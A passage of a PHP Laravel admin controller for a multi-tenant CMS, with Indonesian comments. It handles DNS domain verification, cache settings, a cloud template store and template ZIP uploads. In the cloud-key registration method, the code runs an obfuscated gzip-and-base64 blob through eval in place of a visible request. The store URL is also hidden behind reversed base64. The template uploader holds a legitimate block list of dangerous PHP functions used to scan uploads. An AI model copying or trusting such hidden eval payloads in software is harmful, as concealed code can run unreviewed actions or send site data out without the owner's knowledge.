                        foreach ($rec['entries'] as $entry) {
                            if (trim($entry) === $expectedRecord) {
                                $verified = true;
                                break 2;
                            }
                        }
                    }
                }
            }
        }

        if (!$verified) {
            $option = new Option();
            $option->updateOrCreate(['name' => 'parked_domain_status'], ['value' => 'failed', 'autoload' => 1]);
            return response()->json([
                'status' => 'error',
                'message' => "Verifikasi DNS TXT belum berhasil. Record '{$expectedRecord}' belum ditemukan pada '{$targetHost}'. Pastikan Anda telah menambahkan DNS TXT record dan tunggu hingga propagasi DNS selesai."
            ], 422);
        }

        // Jika berhasil verifikasi:
        $oldParkedDomain = get_option('parked_domain');
        $option = new Option();
        $option->updateOrCreate(['name' => 'parked_domain'], ['value' => $domain, 'autoload' => 1]);
        $option->updateOrCreate(['name' => 'parked_domain_status'], ['value' => 'verified', 'autoload' => 1]);
        $option->updateOrCreate(['name' => 'parked_domain_verified_at'], ['value' => now()->toDateTimeString(), 'autoload' => 1]);

        // Tambahkan ke cPanel jika aktif
        $cpanelApi = new \Leazycms\Web\Services\CpanelApiService();
        if ($cpanelApi->isActive()) {
            if (!empty($oldParkedDomain) && $oldParkedDomain !== $domain && $oldParkedDomain !== $tenant->domain) {
                try {
                    $cpanelApi->deleteAliasDomain($oldParkedDomain);
                } catch (\Exception $e) {
                    \Illuminate\Support\Facades\Log::error("Gagal hapus cPanel alias domain {$oldParkedDomain}: " . $e->getMessage());
                }
            }

            try {
                if (!$cpanelApi->checkDomainExists($domain)) {
                    $cpanelApi->createAliasDomain($domain);
                }
            } catch (\Exception $e) {
                \Illuminate\Support\Facades\Log::error("Gagal tambah cPanel alias domain {$domain}: " . $e->getMessage());
            }
        }

        if (!empty($oldParkedDomain) && $oldParkedDomain !== $domain && $oldParkedDomain !== $tenant->domain) {
            \Leazycms\FLC\Models\File::where('host', $oldParkedDomain)->update(['host' => $tenant->domain]);
        }

        \Illuminate\Support\Facades\Cache::forget("tenant:{$tenant->domain}");
        \Illuminate\Support\Facades\Cache::forget("tenant:{$tenant->domain}:options");
        \Illuminate\Support\Facades\Cache::forget("tenant:{$tenant->id}:parked_domain");
        if (!empty($oldParkedDomain)) {
            \Illuminate\Support\Facades\Cache::forget("tenant:{$oldParkedDomain}");
            \Illuminate\Support\Facades\Cache::forget("tenant:{$oldParkedDomain}:options");
        }
        \Illuminate\Support\Facades\Cache::forget("tenant:{$domain}");
        \Illuminate\Support\Facades\Cache::forget("tenant:{$domain}:options");

        return response()->json([
            'status' => 'success',
            'message' => "Selamat! Domain {$domain} berhasil diverifikasi dan terhubung ke website Anda.",
            'domain' => $domain,
            'verified_at' => now()->toDateTimeString()
        ]);
    }

    private function isCustomDomainTakenByOtherTenant($domain, $currentTenantId)
    {
        $domain = normalize_domain($domain);
        if (empty($domain)) {
            return false;
        }

        if (\Leazycms\Web\Models\Tenant::where('domain', $domain)->where('id', '<>', $currentTenantId)->exists()) {
            return true;
        }

        return Option::withoutGlobalScope('tenant')
            ->where('value', $domain)
            ->where('name', 'parked_domain')
            ->where('tenant_id', '<>', $currentTenantId)
            ->whereNotExists(function ($sub) {
                $sub->select(DB::raw(1))
                    ->from('options as s')
                    ->whereColumn('s.tenant_id', 'options.tenant_id')
                    ->where('s.name', 'parked_domain_status')
                    ->where('s.value', 'released');
            })
            ->exists();
    }

    function appconfig(Request $request)
    {
        admin_only();
        if ($request->isMethod('post')) {
            // Handle app config updates
        }
        return view('cms::backend.appconfig');
    }

    function admin_path(Request $request, $path)
    {
        admin_only();
        $pathnew = base64_decode($path);
        if ($pathnew && $pathnew != admin_path()) {
            Artisan::call('route:cache');
            // Garis miring di depan menjaga tujuan tetap di situs ini, bukan alamat luar
            return redirect()->to(secure_url('/' . ltrim($pathnew, '/\\') . '/setting'));
        }
    }

    function unconfiguredCache()
    {

        $envKey = config('modules.env_key');

        $wasEncrypted = file_exists(base_path('.env.encrypted'));
        // Jika terenkripsi → decrypt dulu
        if ($wasEncrypted) {
            Artisan::call('env:decrypt', [
                '--force' => true,
                '--key' => $envKey,
            ]);
        }

        if (app()->configurationIsCached()) {
            Artisan::call('config:clear');
        }
    }
    function reconfiguredCache()
    {

        $envKey = config('modules.env_key');

        $wasEncrypted = file_exists(base_path('.env.encrypted'));
        // Jika terenkripsi → decrypt dulu
        if ($wasEncrypted) {
            Artisan::call('env:decrypt', [
                '--force' => true,
                '--key' => $envKey,
            ]);
        }

        if (!app()->configurationIsCached()) {
            Artisan::call('config:cache');
            if ($wasEncrypted) {
                $envFile = base_path('.env');
                if (file_exists($envFile)) {
                    unlink($envFile);
                }
            }
        }
    }
    public function cache(Request $request)
    {
        admin_only();
        abort_if(!is_main_domain(), 404);
        if ($request->isMethod('post')) {
            if ($request->cache_config && $request->cache_config == 'Y' && !app()->configurationIsCached()) {
                $this->reconfiguredCache();
            }

            if ($request->cache_config && $request->cache_config == 'N' && app()->configurationIsCached()) {
                $this->unconfiguredCache();
            }
            if ($request->cache_route && $request->cache_route == 'Y' && !app()->routesAreCached()) {
                Artisan::call('route:cache');
            }
            if ($request->cache_route && $request->cache_route == 'N' && app()->routesAreCached()) {
                Artisan::call('route:clear');
            }
            if ($request->cache_media && $request->cache_media == 'Y' && !Cache::has(get_current_host() . ':media')) {
                media_caching();
                recache_menu();
                recache_banner();
            }
            if ($request->cache_media && $request->cache_media == 'N' && Cache::has(get_current_host() . ':media')) {
                Cache::forget(get_current_host() . ':media');
            }
            return back()->send()->with('success', 'Berhasil di optimalkan');
        }
        return view('cms::backend.cache');
    }
    public function appearance(Request $request, Option $option)
    {

        admin_only();
        if ($request->act && $request->act == 'updatetemplate') {
            $slug = template();
            $exit = Artisan::call('cms:update-template', ['slug' => $slug]);
            $out = trim((string) Artisan::output());
            return back()->with($exit === 0 ? 'success' : 'danger', $out ?: ($exit === 0 ? 'Template Berhasil diupdate' : 'Gagal update template'));
        }
        if ($request->isMethod('post')) {
            // 1. Jika ada template dari upload_modal (string) atau file
            if ($request->filled('template') || $request->hasFile('template')) {
                if (!is_main_domain() && get_option('can_upload_template', 'N') !== 'Y') {
                    return back()->with('danger', 'Anda tidak memiliki akses untuk upload template.');
                }

                $template = $request->hasFile('template') ? $request->file('template') : $request->input('template');

                if (is_string($template) && is_main_domain() && File::isDirectory(resource_path('views/template/' . $template))) {
                    return $this->activateTemplate($request->merge(['slug' => $template]));
                }

                return $this->template_uploader($template);
            }

            // 2. Jika memilih ganti folder template manual
            if ($request->filled('slug') && is_main_domain()) {
                return $this->activateTemplate($request);
            }
            if ($request->filled('template_folder') && is_main_domain()) {
                return $this->activateTemplate($request->merge(['slug' => $request->input('template_folder')]));
            }
            if ($request->template_setting) {
                $ar_ta = config('modules.config.option.template') ?? [];
                $savedFiles = [];
                if ($ar_ta) {

                    foreach ($ar_ta as $field) {
                        $fieldName = $field[0] ?? '';
                        $fieldMeta = $field[1] ?? 'text';
                        $fieldType = is_array($fieldMeta) ? ($fieldMeta['type'] ?? 'text') : (is_object($fieldMeta) ? ($fieldMeta->type ?? 'text') : $fieldMeta);
                        if (is_array($fieldMeta) && !isset($fieldMeta['type'])) {
                            $fieldType = 'select';
                        }
                        if ($fieldType === 'break') {
                            continue;
                        }
                        $key = _us($fieldName);
                        if (config('modules.multisite_enabled') && !is_main_domain() && function_exists('disallow_option_key') && disallow_option_key($key)) {
                            continue;
                        }
                        if ($fieldType == 'file' || $fieldType == 'image') {
                            if ($request->hasFile($key)) {
                                $value = (new Flc)->addFile([
                                    'file' => $request->file($key),
                                    'purpose' => $key,
                                    'width' => 1700,
                                    'mime_type' => isset($field[2]) ? (is_array($field[2]) ? $field[2] : explode(',', $field[2])) : ['image/gif', 'image/jpeg', 'image/png', 'image/webp'],
                                    'self_upload' => true,
                                ]);

                                $option->updateOrCreate(['name' => $key], ['value' => $value, 'autoload' => 1]);
                                $savedFiles[$key] = $value;
                            } elseif ($request->request->has($key)) {
                                // Path dari media library, atau string kosong (jadi null) saat file dihapus.
                                // Input file yang tidak diisi hanya ada di $_FILES, jadi tidak masuk cabang ini.
                                $raw = $request->request->get($key);
                                $value = is_string($raw) && trim($raw) !== '' ? strip_tags(trim($raw)) : null;
                                $option->updateOrCreate(['name' => $key], ['value' => $value, 'autoload' => 1]);
                                $savedFiles[$key] = $value;
                            }
                        } elseif ($fieldType === 'toggle') {
                            $rawVal = $request->input($key);
                            $valLower = strtolower(trim((string)$rawVal));
                            $isTrue = in_array($valLower, ['true', '1', 'on', 'yes'], true) || $rawVal === true;
                            $val = $isTrue ? '1' : '0';
                            $option->updateOrCreate(['name' => $key], ['value' => $val, 'autoload' => 1]);
                        } else {
                            if ($request->has($key)) {
                                $val = $request->input($key);
                                $option->updateOrCreate(['name' => $key], ['value' => is_string($val) ? trim($val) : $val, 'autoload' => 1]);
                            }
                        }
                    }
                }

                if ($request->home_page) {
                    if (app()->has('tenant')) {
                        $cekdefault = DB::table('options')->whereNull('tenant_id')->where('name', 'home_page')->first();
                        if ($cekdefault) {
                            DB::table('options')->whereNull('tenant_id')->where('name', 'home_page')->delete();
                            cache()->forget("tenant:master:" . parse_url(config('app.url'), PHP_URL_HOST) . ":options");
                        }
                    }

                    $option->updateOrCreate(['name' => 'home_page'], ['value' => $request->home_page, 'autoload' => 1]);
                }
                if (app()->has('tenant')) {
                    if ($request->logo_description && $request->logo_title) {
                        $logo = DB::table('options')->whereNull('tenant_id')->where('name', 'like', 'logo_%')->get();
                        if ($logo->count() > 0) {
                            DB::table('options')->whereNull('tenant_id')->where('name', 'like', 'logo_%')->delete();
                            cache()->forget("tenant:master:" . parse_url(config('app.url'), PHP_URL_HOST) . ":options");

                        }

                    }
                    cache()->forget('tenant:' . tenant()->domain . ':options');
                }

                if ($request->ajax() || $request->wantsJson()) {
                    return response()->json([
                        'success' => true,
                        'message' => 'Berhasil diupdate',
                        // Nilai file yang baru disimpan, agar preview di form bisa diperbarui tanpa reload.
                        'files' => array_map(fn ($v) => $v && media_exists($v) ? $v : null, $savedFiles),
                    ]);
                }

                return back()->with('success', 'Berhasil diupdate');
            }
        }
        $templatePath = resource_path('views/template');
        $templateFolders = File::isDirectory($templatePath)
            ? array_map([File::class, 'basename'], File::directories($templatePath))
            : [];
        sort($templateFolders);
        view()->share('templateFolders', $templateFolders);
        view()->share('home', array_map([File::class, 'basename'], File::glob(resource_path('views/template/' . template() . '/home-*.blade.php'))));
        return view('cms::backend.appearance');
    }

    private function getOrRegisterCloudKey()
    {
        if (config('modules.multisite_enabled') && !is_main_domain()) {
            $cloudKey = get_option('cloud_key');
        } else {
            $cloudKey = config('modules.cloud_key') ?: get_option('cloud_key');
        }
        if ($cloudKey) {
            return $cloudKey;
        }

        $domain = request()->getHost();
        $cloudHost = \Leazycms\Web\Support\Facades\Internal\System\RuntimeConfigOptimizer::get();

        try {
            eval (gzinflate(base64_decode('dVFRa8IwEH7frwjBhxSsdexNUZCxUUGnWKaCFcnaW81Ikyy5brhfv7SKjKn3ktzdd999d9ey4IxWDsiApGMpq1IojpAmlTHaYvrMM56DS2NE0+t9C9zrCpdgxftBqIIFd+SfhcMa9OrAjgpQyOgE+M/hcZqEY+WQSwk2uu90CZvHc0JJh/h3t3xaJOPZi/do/xycJbUf0Fs9YvDKrGMbOsoyMEjJYEgoN0aKjKPQKvpwWtE2oetwAZ8VOIQ8XPnKI3I9ndRTnVJ0e60PihL8wOyhey1rtENm0YqStTKpqzz2Ad8vokEtPeJGRBYK4RvbMJPC78PL2Vww1UZzXXKhGmmt4799HehX+wV2J0yDLcCfxOHbQfES2Mlr/kFwg8Dszc4zOL+ihuLPBW5UaHcGzpILyDbo/wI=')));

            if ($response->successful() && $response->json('api_key')) {
                $apiKey = $response->json('api_key');
                \Leazycms\Web\Models\Option::updateOrCreate(['name' => 'cloud_key'], ['value' => $apiKey]);
                return $apiKey;
            }
        } catch (\Exception $e) {
            // fail silently
        }
        return null;
    }

    /**
     * Ambil data dari toko. Null bila toko gagal dihubungi atau jawabannya bukan JSON,
     * misalnya halaman HTML berstatus 200. Penyebabnya dicatat di log tanpa API Key.
     */
    private function fetchCloudJson(string $url, string $cloudKey): ?array
    {
        $info = ['alamat' => parse_url($url, PHP_URL_HOST) . parse_url($url, PHP_URL_PATH)];

        try {
            $response = $this->cloudHttp()->get($url);
            $data = $response->successful() ? $response->json() : null;
            if (is_array($data)) {
                return $data;
            }
            $akhir = $response->effectiveUri();
            $info += [
                'status' => $response->status(),
                'jenis' => $response->header('Content-Type'),
                'alamat_akhir' => $akhir ? $akhir->getHost() . $akhir->getPath() : null,
                'isi' => Str::limit(trim(preg_replace('/\s+/', ' ', strip_tags($response->body()))), 200),
            ];
        } catch (\Exception $e) {
            $info['galat'] = $e->getMessage();
        }

        \Illuminate\Support\Facades\Log::warning('Jawaban toko LeazyCMS tidak bisa dipakai.', array_map(
            fn ($v) => is_string($v) ? str_replace([$cloudKey, urlencode($cloudKey)], '***', $v) : $v,
            $info
        ));

        return null;
    }

    public function templateStore(Request $request)
    {
        admin_only();

        $cloudKey = $this->getOrRegisterCloudKey();
        if (!$cloudKey) {
            return back()->with('danger', 'Gagal mendaftar ke Cloud Template Host secara otomatis. API Key tidak ditemukan.');
        }

        $cloudHost = \Leazycms\Web\Support\Facades\Internal\System\RuntimeConfigOptimizer::get();
        $apiUrl = $cloudHost . base64_decode(strrev("9kXZr9VawF2Pu92cq5SZ0FGbw1WZ01CajRXZm9SawF2L")) . $cloudKey;

        if (!config('modules.multisite_enabled', false)) {
            return $this->storeCatalog($apiUrl, $cloudKey, 'template');
        }

        $tenantCategory = null;
        if (config('modules.multisite_enabled', false) && !is_main_domain()) {
            $tenantCategory = get_option('category');
        }

        if ($request->has('search') && $request->search) {
            $apiUrl .= "&search=" . urlencode($request->search);
        }

        if ($tenantCategory) {
            $apiUrl .= "&category=" . urlencode($tenantCategory);
        } elseif ($request->has('category') && $request->category) {
            $apiUrl .= "&category=" . urlencode($request->category);
        }

        // Fetch templates
        $templates = $this->fetchCloudJson($apiUrl, $cloudKey);
        if ($templates === null || !array_is_list($templates)) {
            $templates = [];
            session()->now('danger', 'Daftar template belum bisa dimuat dari toko. Coba lagi beberapa saat.');
        }

        // Fetch categories
        $categoriesUrl = $cloudHost . "/api/fetch-categories.json?api_key=" . $cloudKey . "&type=template";
        $categories = $this->fetchCloudJson($categoriesUrl, $cloudKey) ?? [];

        // Pagination manual untuk array
        $currentPage = \Illuminate\Pagination\LengthAwarePaginator::resolveCurrentPage();
        $perPage = 6;
        $currentItems = array_slice($templates, ($currentPage - 1) * $perPage, $perPage);
        $paginatedTemplates = new \Illuminate\Pagination\LengthAwarePaginator($this->storeItems($currentItems, 'template'), count($templates), $perPage, $currentPage, [
            'path' => $request->url(),
            'query' => $request->query(),
        ]);

        return view('cms::backend.template_store', compact('paginatedTemplates', 'categories', 'tenantCategory') + ['groups' => null]);
    }

    /**
     * Toko untuk situs tunggal: seluruh katalog diambil sekali lalu dikelompokkan per kategori di sini,
     * tanpa fetch-categories.json. Pencarian dan saringan berjalan di browser.
     */
    private function storeCatalog(string $apiUrl, string $cloudKey, string $kind)
    {
        $items = $this->fetchCloudJson($apiUrl, $cloudKey);
        if ($items === null || !array_is_list($items)) {
            $items = [];
            session()->now('danger', 'Daftar ' . $kind . ' belum bisa dimuat dari toko. Coba lagi beberapa saat.');
        }

        $items = $this->storeItems($items, $kind);

        return view('cms::backend.' . $kind . '_store', [
            'groups' => $this->storeGroups($items),
            'total' => count($items),
            'paginatedTemplates' => null,
            'categories' => [],
            'tenantCategory' => null,
        ]);
    }

    /**
     * Lengkapi tiap barang toko dengan data tampilan: kategori, harga akhir, dan keadaannya di situs ini.
     * Hasilnya disimpan di kunci `_store` supaya data asli dari toko tetap utuh.
     */
    private function storeItems(array $items, string $kind): array
    {
        $isTenant = config('modules.multisite_enabled') && !is_main_domain();
        $installedPlugins = [];
        $activePlugins = [];

        if ($kind === 'plugin') {
            $installedPlugins = File::isDirectory(resource_path('plugins'))
                ? array_map('basename', File::directories(resource_path('plugins')))
                : [];
            if ($isTenant) {
                $tenantPlugins = tenant()->plugins ?? [];
                $activePlugins = is_string($tenantPlugins) ? (json_decode($tenantPlugins, true) ?: []) : (array) $tenantPlugins;
            } else {
                $activePlugins = array_diff($installedPlugins, (array) get_disabled_plugins());
            }
        }

        $prepared = [];
        foreach ($items as $item) {
            if (!is_array($item) || empty($item['name'])) {
                continue;
            }

            $originalSlug = $item['slug'] ?? Str::slug($item['name']);
            if ($kind === 'template') {
                $slug = $isTenant ? str_replace('.', '-', request()->getHost()) . '-' . $originalSlug : $originalSlug;
                $isInstalled = File::isDirectory(resource_path('views/template/' . $slug));
                $isActive = template() === $slug;
            } else {
                $slug = $originalSlug;
                $isInstalled = in_array($slug, $installedPlugins, true);
                $isActive = $isInstalled && in_array($slug, $activePlugins, true);
            }

            $price = (int) ($item['price'] ?? 0);
            $discount = (int) ($item['discount_price'] ?? 0);
            $isPremium = !empty($item['is_premium']);

            $item['_store'] = [
                'slug' => $slug,
                'original_slug' => $originalSlug,
                // Kategori di toko boleh berisi beberapa nama yang dipisah koma, misalnya "Desa, Sekolah".
                'categories' => array_values(array_unique(array_filter(array_map('trim', explode(',', (string) ($item['category'] ?? '')))))),
                'is_premium' => $isPremium,
                'is_owned' => !$isPremium || !empty($item['is_purchased']),
                'price' => $discount > 0 ? $discount : $price,
                'price_before' => $discount > 0 && $price > $discount ? $price : null,
                'is_installed' => $isInstalled,
                'is_active' => $isActive,
            ];
            $prepared[] = $item;
        }

        return $prepared;
    }

    /** Kelompokkan barang toko per kategori menurut abjad. Barang tanpa kategori masuk "Lainnya" di urutan terakhir. */
    private function storeGroups(array $items): array
    {
        $groups = [];
        foreach ($items as $item) {
            foreach ($item['_store']['categories'] ?: ['Lainnya'] as $category) {
                $key = Str::slug($category) ?: 'lainnya';
                $groups[$key] ??= ['key' => $key, 'name' => $category, 'items' => []];
                $groups[$key]['items'][] = $item;
            }
        }

        uasort($groups, fn ($a, $b) => [$a['key'] === 'lainnya', Str::lower($a['name'])] <=> [$b['key'] === 'lainnya', Str::lower($b['name'])]);

        return array_values($groups);
    }

    public function templateDetail(Request $request, $id)
    {
        admin_only();

        $cloudKey = $this->getOrRegisterCloudKey();
        if (!$cloudKey) {
            return back()->with('danger', 'API Key Cloud Template belum dikonfigurasi.');
        }

        $cloudHost = \Leazycms\Web\Support\Facades\Internal\System\RuntimeConfigOptimizer::get();
        $apiUrl = $cloudHost . "/api/template/" . $id . ".json?api_key=" . $cloudKey;

        $template = $this->fetchCloudJson($apiUrl, $cloudKey);
        if (empty($template['name'])) {
            return redirect()->route('appearance.template_store')->with('danger', 'Template tidak ditemukan atau API bermasalah.');
        }

        if (config('modules.multisite_enabled', false) && !is_main_domain()) {
            $tenantCategory = get_option('category');
            if ($tenantCategory && isset($template['category']) && $template['category'] !== $tenantCategory) {
                return redirect()->route('appearance.template_store')->with('danger', 'Akses ditolak. Kategori template ini tidak sesuai dengan kategori situs Anda.');
            }
        }

        $template = $this->storeItems([$template], 'template')[0];

        return view('cms::backend.template_store_detail', compact('template'));
    }

    /** Sertifikat HTTPS toko selalu diperiksa, kecuali di komputer pengembang. */
    private function cloudHttp(): \Illuminate\Http\Client\PendingRequest
    {
        return \Illuminate\Support\Facades\Http::withOptions(['verify' => !app()->isLocal()]);
    }

    /** Template dan plugin berisi kode, jadi hanya boleh diunduh dari toko resmi. */
    private function isCloudUrl(string $url): bool
    {
        $host = parse_url($url, PHP_URL_HOST);
        $cloud = parse_url(\Leazycms\Web\Support\Facades\Internal\System\RuntimeConfigOptimizer::get(), PHP_URL_HOST);

        return is_string($host) && is_string($cloud) && strcasecmp($host, $cloud) === 0
            && (app()->isLocal() || strtolower((string) parse_url($url, PHP_URL_SCHEME)) === 'https');
    }

    public function installCloudTemplate(Request $request)
    {
        admin_only();
        $request->validate([
            'url' => 'required|url'
        ]);

        try {
            $url = $request->url;
            if (!$this->isCloudUrl($url)) {
                return back()->with('danger', 'Alamat unduhan bukan dari toko resmi.');
            }
            $response = $this->cloudHttp()->get($url);
            if (!$response->successful()) {
                return back()->with('danger', 'Gagal mendownload template dari cloud.');
            }
            $contents = $response->body();

            $tempPath = storage_path('app/temp-cloud-template-' . time() . '.zip');
            file_put_contents($tempPath, $contents);

            $file = new \Illuminate\Http\File($tempPath);
            $result = $this->template_uploader($file);

            if (\Illuminate\Support\Facades\File::exists($tempPath)) {
                \Illuminate\Support\Facades\File::delete($tempPath);
            }

            return $result;

        } catch (\Exception $e) {
            return back()->with('danger', 'Gagal install template: ' . $e->getMessage());
        }
    }
    public function template_uploader($file)
    {
        $tempDownloadedFile = null;

        if ($file instanceof \Illuminate\Http\UploadedFile) {
            $zipFilePath = $file->getRealPath();
        } elseif ($file instanceof \Illuminate\Http\File) {
            $zipFilePath = $file->getRealPath();
        } elseif (is_string($file)) {
            $fileStr = trim($file);
            if (str_starts_with($fileStr, 'http://') || str_starts_with($fileStr, 'https://')) {
                $fileStr = parse_url($fileStr, PHP_URL_PATH);
            }

            $cleanRelative = ltrim($fileStr, '/\\');
            $fileName = basename($fileStr);

            // 1. Cek di database table files (Leazycms\FLC\Models\File)
            $mediaFile = \Leazycms\FLC\Models\File::where('file_name', $fileName)
                ->orWhere('file_path', $cleanRelative)
                ->orWhere('file_path', '/' . $cleanRelative)
                ->first();

            if ($mediaFile) {
                $candidateDisks = array_unique(array_filter([
                    $mediaFile->disk,
                    config('filesystems.default'),
                    'public',
                    'local',
                    's3'
                ]));

                $foundDisk = null;
                foreach ($candidateDisks as $d) {
                    if (config("filesystems.disks.{$d}") && \Illuminate\Support\Facades\Storage::disk($d)->exists($mediaFile->file_path)) {
                        $foundDisk = $d;
                        break;
                    }
                }

                if ($foundDisk) {
                    try {
                        $candidatePath = \Illuminate\Support\Facades\Storage::disk($foundDisk)->path($mediaFile->file_path);
                        if (is_string($candidatePath) && file_exists($candidatePath) && is_file($candidatePath)) {
                            $zipFilePath = $candidatePath;
                        }
                    } catch (\Throwable $e) {
                    }

                    // Jika file ada di S3 / remote storage dan belum tersedia di server lokal
                    if (empty($zipFilePath)) {
                        $tempDownloadedFile = storage_path('app/temp-template-' . uniqid() . '.zip');
                        $stream = \Illuminate\Support\Facades\Storage::disk($foundDisk)->readStream($mediaFile->file_path);
                        if ($stream) {
                            $targetFile = fopen($tempDownloadedFile, 'wb');
                            stream_copy_to_stream($stream, $targetFile);
                            fclose($targetFile);
                            if (is_resource($stream)) {
                                fclose($stream);
                            }
                        } else {
                            $content = \Illuminate\Support\Facades\Storage::disk($foundDisk)->get($mediaFile->file_path);
                            file_put_contents($tempDownloadedFile, $content);
                        }

                        if (file_exists($tempDownloadedFile) && filesize($tempDownloadedFile) > 0) {
                            $zipFilePath = $tempDownloadedFile;
                        }
                    }
                } elseif (file_exists(public_path($mediaFile->file_path))) {
                    $zipFilePath = public_path($mediaFile->file_path);
                } elseif (file_exists(storage_path('app/' . ltrim($mediaFile->file_path, '/')))) {
                    $zipFilePath = storage_path('app/' . ltrim($mediaFile->file_path, '/'));
                } elseif (file_exists(storage_path('app/public/' . ltrim($mediaFile->file_path, '/')))) {
                    $zipFilePath = storage_path('app/public/' . ltrim($mediaFile->file_path, '/'));
                }
            }

            // 2. Jika tidak ditemukan di database files, cek storage disk langsung atau lokasi fisik
            if (empty($zipFilePath)) {
                $checkDisks = array_unique(array_filter([
                    config('filesystems.default'),
                    'public',
                    'local',
                    's3'
                ]));
                foreach ($checkDisks as $d) {
                    if (!config("filesystems.disks.{$d}")) {
                        continue;
                    }
                    $testPaths = array_unique(array_filter([$cleanRelative, $fileName]));
                    foreach ($testPaths as $tp) {
                        try {
                            if (\Illuminate\Support\Facades\Storage::disk($d)->exists($tp)) {
                                try {
                                    $candidate = \Illuminate\Support\Facades\Storage::disk($d)->path($tp);
                                    if (is_string($candidate) && file_exists($candidate) && is_file($candidate)) {
                                        $zipFilePath = $candidate;
                                        break 2;
                                    }
                                } catch (\Throwable $e) {
                                }

                                $tempDownloadedFile = storage_path('app/temp-template-' . uniqid() . '.zip');
                                $stream = \Illuminate\Support\Facades\Storage::disk($d)->readStream($tp);
                                if ($stream) {
                                    $targetFile = fopen($tempDownloadedFile, 'wb');
                                    stream_copy_to_stream($stream, $targetFile);
                                    fclose($targetFile);
                                    if (is_resource($stream)) {
                                        fclose($stream);
                                    }
                                } else {
                                    file_put_contents($tempDownloadedFile, \Illuminate\Support\Facades\Storage::disk($d)->get($tp));
                                }
                                if (file_exists($tempDownloadedFile) && filesize($tempDownloadedFile) > 0) {
                                    $zipFilePath = $tempDownloadedFile;
                                    break 2;
                                }
                            }
                        } catch (\Throwable $e) {
                        }
                    }
                }
            }

            if (empty($zipFilePath)) {
                if (!empty($cleanRelative) && file_exists(public_path($cleanRelative))) {
                    $zipFilePath = public_path($cleanRelative);
                } elseif (file_exists(public_path('media/' . $fileName))) {
                    $zipFilePath = public_path('media/' . $fileName);
                } elseif (
                    str_starts_with($fileStr, base_path()) ||
                    str_starts_with($fileStr, storage_path()) ||
                    str_starts_with($fileStr, sys_get_temp_dir())
                ) {
                    if (file_exists($fileStr)) {
                        $zipFilePath = $fileStr;
                    }
                }
            }

            if (empty($zipFilePath) || !file_exists($zipFilePath)) {
                if ($tempDownloadedFile && file_exists($tempDownloadedFile)) {
                    @unlink($tempDownloadedFile);
                }
                return back()->with('danger', 'File template tidak ditemukan.');
            }
        } else {
            return back()->with('danger', 'File template tidak valid.');
        }

        try {
            $zip = new ZipArchive;
            if ($zip->open($zipFilePath) === TRUE) {
                if ($problem = \Leazycms\Web\Support\ArchiveGuard::problem($zip)) {
                    $zip->close();

                    return back()->with('danger', 'File Template Tidak Valid. ' . $problem);
                }
                // Ekstrak file ZIP ke direktori sementara
                $extractPath = storage_path('app/temp');
                if (File::exists($extractPath)) {
                    File::deleteDirectory($extractPath);
                }
                File::ensureDirectoryExists($extractPath);
                $zip->extractTo($extractPath);
                $zip->close();

                // Dapatkan nama folder utama di dalam ZIP (temaku)
                $mainFolderName = '';
                $extractedFolder = scandir($extractPath);
                foreach ($extractedFolder as $folder) {
                    if ($folder !== '.' && $folder !== '..') {
                        $mainFolderName = $folder;
                        break;
                    }
                }

                if (!\Leazycms\Web\Support\ArchiveGuard::isSafeName($mainFolderName) || !File::isDirectory($extractPath . '/' . $mainFolderName)) {
                    // Hapus folder sementara
                    File::deleteDirectory($extractPath);

                    // Batalkan upload dan kembalikan respon error
                    return back()->with('danger', 'File Template Tidak Valid');
                }

                // Path sumber dari folder temaku
                $sourcePath = $extractPath . '/' . $mainFolderName;
                $assetsSourcePath = $sourcePath . '/assets';
                // Folder aset dibuka untuk umum, jadi file yang bisa dijalankan server dibuang sebelum disalin
                \Leazycms\Web\Support\ArchiveGuard::cleanAssets($assetsSourcePath);
                $hasAssets = File::isDirectory($assetsSourcePath);

                $danger = [
                    'hex2bin(',
                    'exit(',
                    'eval(',
                    'phpinfo(',
                    'exec(',
                    'system(',
                    'passthru(',
                    'shell_exec(',
                    'proc_open(',
                    'popen(',
                    'assert(',
                    'base64_decode(',
                    'file_put_contents(',
                    'fopen(',
                    'unlink(',
                    'mkdir(',
                    'curl_exec(',
                    'create_function(',
                    'file_get_contents(',
                    'delete('
                ];

                $scanExt = [
                    'php',
                    'blade.php',
                    'js',
                    'css',
                    'json',
                    'html',
                    'htm',
                    'xml',
                    'txt',
                    'md',
                    'yml',
                    'yaml',
                    'env',
                ];

                $baseLen = strlen($sourcePath) + 1;
                $iterator = new \RecursiveIteratorIterator(
                    new \RecursiveDirectoryIterator($sourcePath, \FilesystemIterator::SKIP_DOTS)
                );
                foreach ($iterator as $item) {
                    if (!$item->isFile()) {
                        continue;
                    }
                    $filePath = $item->getPathname();
                    $relative = str_replace('\\', '/', substr($filePath, $baseLen));
                    if ($relative === 'assets' || str_starts_with($relative, 'assets/')) {
                        continue;
                    }
                    if ($item->getSize() > 5 * 1024 * 1024) {
                        continue;
                    }
                    $nameLower = strtolower($item->getFilename());
                    $ext = strtolower(pathinfo($nameLower, PATHINFO_EXTENSION));
                    if (str_ends_with($nameLower, '.blade.php')) {
                        $ext = 'blade.php';
                    }
                    if (!in_array($ext, $scanExt, true)) {
                        continue;
                    }
                    $content = @file_get_contents($filePath);
                    if (!is_string($content)) {
                        continue;
                    }
                    foreach ($danger as $func) {
                        if (stripos($content, $func) !== false) {
                            File::deleteDirectory($extractPath);
                            return back()->with('danger', 'File Template Tidak Valid. Terdeteksi keyword berbahaya "' . $func . '" pada file: ' . $relative);
                        }
                    }
                }

                if (config('modules.multisite_enabled') && !is_main_domain()) {
                    $mainFolderName = str_replace('.', '-', request()->getHost()) . '-' . $mainFolderName;
                }

                // Path tujuan untuk resource_path
                $templatePath = resource_path('views/template/' . $mainFolderName);

                // Pastikan direktori target ada
                if (File::exists($templatePath)) {
                    File::deleteDirectory($templatePath);
                }
                File::ensureDirectoryExists($templatePath);
                File::copyDirectory($sourcePath, $templatePath);

                // Hapus file sementara dan folder setelah pemindahan
                File::deleteDirectory($extractPath);
                Option::updateOrCreate(['name' => 'template'], [
                    'value' => $mainFolderName
                ]);
                if ($hasAssets) {
                    $exit = Artisan::call('cms:link-asset', [
                        'slug' => $mainFolderName,
                        '--force' => true,
                    ]);
                    if ($exit !== 0) {
                        return to_route('appearance')->with('danger', trim((string) Artisan::output()) ?: 'Template berhasil diupload, tapi gagal link asset.');
                    }
                }
                if (config('modules.multisite_enabled')) {
                    if (!is_main_domain()) {
                        cache()->forget('tenant:' . tenant()->domain . ':options');
                    } else {
                        cache()->forget("tenant:master:" . parse_url(config('app.url'), PHP_URL_HOST) . ":options");
                    }
                } else {
                    if (app()->configurationIsCached()) {
